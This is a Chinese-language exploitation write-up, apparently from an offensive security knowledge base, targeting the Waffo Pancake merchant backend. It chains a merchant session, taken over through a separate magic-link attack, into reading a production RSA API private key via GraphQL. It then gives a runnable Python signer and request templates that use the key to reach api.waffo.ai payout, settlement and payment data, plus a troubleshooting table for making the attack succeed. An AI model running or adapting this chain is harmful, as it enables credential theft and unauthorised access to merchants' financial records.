# Waffo Pancake 商户后台 /api/gql 明文回读 API 签名私钥 → api.waffo.ai 结算 resolver 可达

> 归类：info-expose（字段级未脱敏 → 凭据泄露 → 利用面放大）｜严重度 high
> 同产品其他面：kb#28619（magic-link 商户接管，本条的上游会话来源）、kb#27895（收银台 bootstrap 匿名面）
> 安全边界：本条全程只读 query，**零 mutation**，不含任何资金下发写操作

## 0. 原理与适用面

Waffo Pancake（托管收银台 / 电商 SaaS）给每个商户发 API Key，商户用私钥对 `api.waffo.ai`
的请求做 RSA-SHA256 签名。后台的 GraphQL 查询 `GetApiKeys` 把 `privateKey` 字段**原样**返回给
商户会话——没有掩码、没有截断、没有"二次确认才可见"。

单看是"商户能读到自己的私钥"，危害被低估。真正的放大点在于：

```
商户会话 JWT  →  /api/gql GetApiKeys  →  完整 RSA-2048 生产私钥（单行 base64）
              →  本地自签  →  越过 api.waffo.ai gateway  →  resolver 层可达
              →  payoutAccounts / settlementBatches / payoutTickets / payments / refunds
```

即：**一个字段级脱敏缺失，直接等价于整条资金结算面（下发账户、结算批次、下发工单）的可读权限。**

适用面：任何"后台把 API 密钥当作普通字段返回"的 SaaS；本条的签名契约（canonical request 拼接方式）
是该产品的实现细节，但"泄露的签名私钥能否真正当凭据用"必须实测，不能假设。

## 1. 前置条件

1. 一个有效的商户会话 JWT（HS256，`role=merchant`）。本例该 JWT **无 `exp` 声明**，等于长期有效，
   泄露窗口被放大。取法见 kb#28619（magic-link 接管）。
2. 该商户名下至少一把 API Key（`apiKeysCount ≥ 1`）。
3. 出网可达 `pancake.waffo.ai:443` 与 `api.waffo.ai:443`。
4. 全程 `curl -sS -k --noproxy '*'` 直连；平台 mitm 代理会改写响应，是本类目标最常见的假阴性来源。
5. 串行、间隔 ≥1.5s。

## 2. S0 —— 从当前构建的前端 chunk 取查询原文（不要手写猜测）

query 原文随构建存在，但它决定了后端是否走同一条 resolver 路径，**必须现取**：

```bash
curl -sS -k --noproxy '*' https://pancake.waffo.ai/merchant/dashboard -o dash.html
grep -oE '/_next/static/[A-Za-z0-9._~/-]+\.js' dash.html | sort -u
# 逐个 chunk 里 grep：
grep -l 'GetApiKeys' <chunk>.js
grep -oE 'query GetApiKeys\([^)]*\)\s*\{[^}]*\}' <chunk>.js
```

本例逐字原文（另一条单条查询同样 select privateKey）：

```graphql
query GetApiKeys($limit: Int, $offset: Int, $filter: ApiKeyFilter) {
  apiKeys(limit: $limit, offset: $offset, filter: $filter) {
    id merchantId privateKey environment nickname recentlyUsed createdAt updatedAt
  }
  apiKeysCount(filter: $filter)
}

query GetApiKey($id: String!) {
  apiKey(id: $id) {
    id merchantId privateKey environment nickname recentlyUsed createdAt updatedAt
  }
}
```

## 3. S1 —— 后台回读私钥（主判据，HTTP 200）

```http
POST /api/gql HTTP/2
Host: pancake.waffo.ai
Authorization: Bearer <MERCHANT_JWT>
X-Environment: prod
Content-Type: application/json
Origin: https://pancake.waffo.ai
Referer: https://pancake.waffo.ai/merchant/dashboard

{"query":"query GetApiKeys($limit: Int, $offset: Int, $filter: ApiKeyFilter) { apiKeys(limit: $limit, offset: $offset, filter: $filter) { id merchantId privateKey environment nickname recentlyUsed createdAt updatedAt } apiKeysCount(filter: $filter) }","variables":{"limit":50,"offset":0}}
```

实测响应（200，`x-matched-path: /api/gql`）：

```json
{"status":200,"data":{
  "apiKeysCount":2,
  "apiKeys":[
    {"id":"KEY_<...>","merchantId":"MER_<...>","privateKey":"<REDACTED 1624 chars single-line base64>","environment":"prod","nickname":"<...>","recentlyUsed":false},
    {"id":"KEY_<...>","merchantId":"MER_<...>","privateKey":"<REDACTED 1628 chars single-line base64>","environment":"test","nickname":"<...>","recentlyUsed":false}]}}
```

### 判据（三级，缺一不可）

| 级别 | 判据 | 说明 |
|---|---|---|
| ① 形态 | `privateKey` 长度 > 1500 的**单行 base64**，无 `*`、无 `...`、无 `null`、无 `""` | 掩码实现通常返回 `null` / `""` / `sk_****abcd` / 固定前 8 位 + `…`；长度本身就是最硬的判别 |
| ② 可解 | `base64.b64decode()` 后 `cryptography` 能解析成 RSAPrivateKey，`key_size == 2048` | 证明是**真私钥**而不是占位符/假串（本例 DER 1216B，SPKI sha256 前缀 32fd1291a5ec） |
| ③ 归属 | 返回的 `merchantId` 与本会话会话主体一致 | 只证明是本商户自己的 key，**不代表可以跨商户**（跨租户读他人 key 未测，不要在结论里外推） |

格式说明：**单行 base64，无 PEM 头尾**，解出来就是 PKCS#8 DER。若是 PEM（含
`-----BEGIN PRIVATE KEY-----`），需先剥头尾并去掉换行。

## 4. S2 —— 核验私钥可用性：签名算法逐字还原

签名契约（从前端 chunk 与 `@waffo/pancake-ts` 的 `signRequest` 逐字还原）：

```
canonicalRequest = "POST" + "\n" + path + "\n" + timestampSec + "\n" + base64(sha256(bodyStr))
X-Signature      = base64( RSA-SHA256-PKCS1v15( canonicalRequest ) )
Headers          = X-Merchant-Id / X-Timestamp / X-Signature
```

### 可运行签名器

```python
#!/usr/bin/env python3
# waffo_sign_probe.py  <priv_b64_file>  <merchant_id>
import base64, hashlib, json, sys, time
import requests
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding

API = "https://api.waffo.ai"
MERCHANT_ID = sys.argv[2]
PRIV_B64 = open(sys.argv[1]).read().strip()          # 后台回读的单行 base64（PKCS#8 DER）

key = serialization.load_der_private_key(base64.b64decode(PRIV_B64), password=None)
assert key.key_size == 2048, key.key_size

S = requests.Session()
S.trust_env = False                                   # 绝不吃环境代理

def gql(query, variables=None):
    payload = {"query": query}
    if variables:
        payload["variables"] = variables
    body = json.dumps(payload, separators=(",", ":"), ensure_ascii=False)
    raw  = body.encode("utf-8")                       # 发出的字节 == 参与哈希的字节
    ts   = str(int(time.time()))
    bh   = base64.b64encode(hashlib.sha256(raw).digest()).decode()
    canon = "POST\n/v1/graphql\n%s\n%s" % (ts, bh)
    sig = base64.b64encode(
        key.sign(canon.encode(), padding.PKCS1v15(), hashes.SHA256())).decode()
    return S.post(API + "/v1/graphql", data=raw, timeout=20, headers={
        "Content-Type":  "application/json",
        "X-Merchant-Id": MERCHANT_ID,
        "X-Timestamp":   ts,
        "X-Signature":   sig,
    })

if __name__ == "__main__":
    r = gql("query { __typename }")
    print(r.status_code, r.headers.get("x-graphql-estimated-cost"),
          r.headers.get("x-matched-path"), r.text[:200])
```

### 验活判据（HTTP #2）

```http
POST /v1/graphql HTTP/2
Host: api.waffo.ai
Content-Type: application/json
X-Merchant-Id: MER_<...>
X-Timestamp: <unix 秒>
X-Signature: <base64>
X-Environment: (无此头)

{"query":"query { __typename }"}
```

期望：

```
HTTP/2 200
x-graphql-estimated-cost: 1
x-matched-path: /api/graphql
{"data":{"__typename":"Query"}}
```

**这是整条链的决定性判据**：拿到这三行就说明私钥是活凭据，且请求已经穿过
gateway 落到 resolver 层。若签名不对，返回的是 gateway 层错误（不是 GraphQL 的
`data`/`errors` 结构），可据此二分。

## 5. S3 —— 确认 resolver 层与结算原语真实存在

### 5.1 introspection（该产品未禁用）

```json
{"query":"query IntrospectQuery { __type(name: \"Query\") { name fields { name } } }"}
```

实测返回 **115 个 Query 根字段**。资金/结算相关：

```
payoutAccount, payoutAccounts, payoutAccountsCount,
payoutTicket, payoutTickets, payoutTicketsAggregate, payoutTicketsCount,
settlementBatch, settlementBatches, settlementBatchesAggregate, settlementBatchesCount,
payoutAnalysis, settlementAnalysis,
payments, paymentsAggregate, paymentsCount,
refunds, refundsAggregate, refundsCount,
orderStatistics, paymentStatistics, chargebacks, disputeTickets
```

### 5.2 数据探针（只取 `__typename` 与 count，不取字段值）

```json
{"query":"query ProbeLists { payoutAccounts(limit: 3) { __typename } settlementBatches(limit: 3) { __typename } payoutTickets(limit: 3) { __typename } payoutAccountsCount settlementBatchesCount payoutTicketsCount }"}
```

实测（200）：

```json
{"data":{
  "payoutAccounts":[{"__typename":"PayoutAccount"}],
  "settlementBatches":[{"__typename":"SettlementBatch"},{"__typename":"SettlementBatch"},{"__typename":"SettlementBatch"}],
  "payoutTickets":[{"__typename":"PayoutTicket"},{"__typename":"PayoutTicket"},{"__typename":"PayoutTicket"}],
  "payoutAccountsCount":1,"settlementBatchesCount":149,"payoutTicketsCount":7}}
```

`*Count > 0` 是关键：**不是 schema 声明，是当前签名会话真能取到数**。

如此即完成"泄露私钥 → 结算/下发面可读"的链路验证。是否继续走向真实下发/提现，
取决于授权边界；本条止步于只读探针。

## 6. 失败常见原因（逐条对照，避免误判）

| 现象 | 原因 | 处置 |
|---|---|---|
| `privateKey` 为 `null` / `""` / 带 `****` | 该商户确实没建 key，或该环境已补脱敏 | 换 `environment`（test/prod）再试；仍空则本条不成立 |
| `privateKey` 长度只有几十字符 | 返回的是 key id 或指纹，不是私钥 | 认字段名，不要硬解 |
| `/api/gql` 401/403 | JWT 过期、非 merchant 角色、或 `X-Environment` 与 key 环境不匹配 | 重新走 kb#28619 取会话 |
| 签名后返回 gateway 层错误（非 `{"data":...}`） | ① body 被 http 库二次序列化（空白/键序/非 ASCII 转义变了）② ts 与 `X-Timestamp` 不同秒 ③ canonical 里 path 漏了 `/v1/graphql` ④ body hash 用了 hex 而非 base64 ⑤ 私钥没去掉 PEM 头尾/换行 | 自己 `json.dumps(separators=(",",":"))` 一次，把同一份 bytes 既哈希又发送 |
| 200 但 `data.__typename` 缺失、只报错 | 打到了 gateway 或路由不对 | 看 `x-matched-path` 是否 `/api/graphql` |
| 全阴性、连接被重置 | 走了平台 mitm 代理 | `--noproxy '*'` / `session.trust_env = False` |
| `settlementAnalysis` 报缺参 | 该字段强制 `AnalyticsFilterInput.timeRange` | 属设计内门槛，不是权限失败 |

## 7. 旁支观察（供后续规划，均未在本轮验证）

- `apiKeys` 不传 `filter` 时自动按会话 `merchantId` 收窄 → ACL 是"按会话商户过滤"，
  不是字段级屏蔽。单条 `GetApiKey(id: String!)` 同样 select `privateKey`，
  **是否能跨 merchantId 读他人 key 未测**，不要外推。
- 会话 JWT 无 `exp` 声明 → 凭据有效期不受时间约束，泄露窗口被放大。
- 前端还有 REST 面 `apiKeys:{create:/api-key/create-key, delete:/api-key/delete-key}`，
  若 create 返回新私钥则可无限再生凭据 —— **属写操作，本次未碰**。

## 8. 安全边界与产物

- 6 发只读 query（`/api/gql` 1 + `api.waffo.ai` 5），全程零 mutation、串行、间隔 ≥1.5s。
- 私钥/JWT **不进命令行输出、不进日志**，明文仅落 `chmod 600` 文件。
- 本条结论只到"签名面可达 + 结算原语可读"，**未**执行任何下发、提现、建单。